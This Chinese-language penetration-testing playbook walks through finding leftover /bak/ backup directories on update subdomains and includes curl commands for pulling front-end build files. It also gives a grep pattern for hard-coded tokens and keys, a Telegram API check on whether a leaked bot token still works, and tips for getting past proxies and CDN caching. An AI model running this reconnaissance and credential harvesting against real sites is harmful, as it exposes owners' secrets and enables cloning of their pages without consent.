# 更新/分发子域遗留 /bak/ 备份目录：整站前端制品匿名可读 + 脚本内硬编码第三方凭据

## 适用面
对象是"补丁 / 更新包 / 启动器 / 静态资源"分发类子域（update*、download*、patch*、cdn*、dl*），
常用于放客户端整包、launcher 更新检查与静态前端。历史上极易残留 bak/、backup/、old/、test/ 目录，
且这些目录往往绕过主站访问控制，直接由 nginx / CDN 原样吐出。

## 前置条件
- 目标可达；典型前置是 CDN（本例 CloudFront：响应头 `x-cache`、`via: ...cloudfront.net`），源站 nginx。
- 无需任何凭据或 Cookie，全部为匿名只读 GET。
- 请求间隔 ≥3s；出口代理对响应体里含 `<script>` 等标签的请求更容易封，必要时改只取响应头。

## 0. 必做基线对照（防误判）
```bash
UA="Mozilla/5.0 ..."   # 用统一 UA
curl -sS -A "$UA" -o /dev/null -w '%{http_code} %{size_download}\n' https://update9.<DOMAIN>/
curl -sS -A "$UA" -o /dev/null -w '%{http_code} %{size_download}\n' https://update9.<DOMAIN>/zz_rand_918273.html
```
本例：`/` → 403/146，随机名 → 404/146。**同一字节数 = 站点统一错误页**，
后面任何响应只有尺寸/etag/md5 与该基线不同，才算真实文件。

## 1. 探测遗留备份目录
```bash
curl -sS -A "$UA" -D - https://update9.<DOMAIN>/bak/
```
本例判据：
- `HTTP/2 200`，`content-length: 640`，`etag: "69e7714d-280"`，`last-modified: Tue, 21 Apr 2026 12:45:01 GMT`
- 正文 `<title>Doming</title>`，JS 里把 iframe 的 src 设为 `https://<运营站域名>/DominoHub/index.html?time=<ts>`

要点：**/bak/ 不是目录列举**（没有 "Index of /"），而是一个跳板页。
这个 iframe 的目标主机与子路径，就是"备份的是哪个运营站 / 真实目录名"的直接线索，务必顺着打。

候选清单：`bak/ backup/ bak2/ old/ test/ src/ dist/ build/ www/ web/ 2024/ 2025/`
配合 `index.html / index.htm`；也可用 HEAD 先筛。

## 2. 拉整站前端制品
```bash
curl -sS -A "$UA" https://update9.<DOMAIN>/bak/DominoHub/index.html
curl -sS -A "$UA" https://update9.<DOMAIN>/bak/DominoHub/Build/DominoHubPWA.loader.js
```
本例：index.html → `200 / 5560B / <title>Unity WebGL Player | Domino Hub v0.0.9</title>`，
内含 `ScriptJS/gate-protect.js`、`nd-unisdk-telegram.*.min.js`、`TelegramLog.js`、`zf-cody.js`，
`buildUrl="Build"`，`DominoHubPWA.{loader.js,data.br,framework.js.br,wasm.br}`；
loader.js → `200 / 20680B`（正常 Unity loader 内容，确认制品完整可用）。

做法：从 index.html 里抽全部 `src=` / `buildUrl` 拼出的路径，逐个拉；
命中的目录就是**源码级前端制品**，可据此复刻/克隆该运营入口。

## 3. 前端脚本里 grep 硬编码凭据
```bash
# 把所有 .js 拉到本地后统一扫
grep -nEi '(bot_?token|botToken|chat_?id|chatId|api[_-]?key|apikey|secret|access[_-]?token|Bearer |sk-[A-Za-z0-9]{16,}|AKIA[0-9A-Z]{16})' js/*.js
```
本例命中 `ScriptJS/TelegramLog.js`（`200 / 486B`）：
```js
function ...() {
  return;                                     // ← 死代码，但内容照样随文件公开
  const botToken = '<REDACTED>';
  const chatId   = '<REDACTED>';
}
```
教训：`return;` / 注释 / 已废弃分支**不构成保护**——文件被匿名可读，就等于凭据公开。

## 4. 凭据有效性只读确认（严格只读，不做任何写操作）
```bash
curl -sS "https://api.telegram.org/bot<TOKEN>/getMe"
```
判读：
- `200 {"ok":true,"result":{...}}` → 令牌有效；此时最多只读 `getUpdates` / `getChat`，**不要发消息**
- `401 {"ok":false,"error_code":401,"description":"Unauthorized"}` → 已吊销，仅剩"泄露"事实
本例为 401，因此该凭据不构成本次可利用的控制通道。

## 5. 危害上限判定：是否通向控制面
顺着 iframe 目标主机继续打：
```bash
for p in / /DominoHub/index.html /robots.txt /login /admin; do
  curl -sS -A "$UA" -o /dev/null -w "$p %{http_code} %{size_download}\n" "https://<运营站域名>$p"
done
```
本例结果：
- `/` → 200/640B，md5 与 `/bak/` 的 Doming 页**逐字节相同**（说明 /bak/ 就是生产页副本）
- `/DominoHub/index.html` → 200/5570B
- `/robots.txt`、`/login`、`/admin` → 全部 **404/548B 且同一 md5**

判据：三条 404 的字节数与 md5 完全一致 = nginx 统一 404 页，不是"接口存在但拒绝"。
⇒ 无登录门、无控制台壳、无匿名 API，未触及控制面，危害止于前端源码/制品与凭据泄露。

## 失败时的常见原因
- **把统一错误页当命中**：没做第 0 步基线对照，200/404 的字节数与基线完全相同。
- **CDN 缓存了旧 403/404**：加随机 query（`?r=<rand>`）或换 Host 再试。
- **出口代理拦截含标签的响应**：`-o /dev/null` 只取状态码/长度，或直连绕代理。
- **只有 /bak/ 200、子路径 403**：源站对子目录做了 deny；从跳板页 JS 里解析真实主机与路径再打。
- **看到 iframe 跳板页就收手**：跳板页本身没内容，价值在它指向的真实目录。

## 已证否 / 边界（negative）
- `/bak/` 不是目录列举，不要指望列目录。
- 运营入口为纯静态 WebGL PWA，无 `login/admin/robots.txt`，前端制品泄露即上限。
- 泄露的 botToken 已被吊销（getMe 401），不构成可用控制通道。
